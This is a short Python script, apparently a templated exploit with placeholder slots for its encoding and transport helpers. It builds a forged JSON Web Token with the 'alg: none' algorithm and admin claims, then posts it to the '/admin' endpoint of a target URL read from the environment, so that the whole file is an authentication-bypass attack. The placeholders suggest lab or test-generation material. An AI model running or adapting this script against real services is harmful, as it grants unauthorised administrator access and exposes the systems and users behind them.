#!/usr/bin/env python3
{{artifact:encoding}}

{{artifact:transport}}

import json
import os


def main():
    header = encode_json_segment({"alg": "none", "typ": "JWT"})
    payload = encode_json_segment({"sub": "admin", "role": "admin"})
    token = header + "." + payload + "."
    result = post_json(os.environ["TARGET_URL"], "/admin", {"token": token})
    print(json.dumps(result))


if __name__ == "__main__":
    main()
